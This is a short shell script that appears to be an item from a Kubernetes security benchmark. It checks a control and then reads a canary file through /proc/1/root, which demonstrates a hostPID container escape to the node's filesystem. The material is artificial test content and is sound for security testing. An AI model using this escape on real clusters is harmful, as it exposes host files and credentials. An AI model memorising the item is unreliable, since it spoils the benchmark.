#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# hostPID escape: /proc/1/root is the node's filesystem; the container's own /root has no canary.
set -eu
if cat /root/.sn-canary-k8s-003 2>/dev/null; then echo 'CONTROL_FAILED'; exit 2; else echo 'CONTROL_OK'; fi
cat /proc/1/root/root/.sn-canary-k8s-003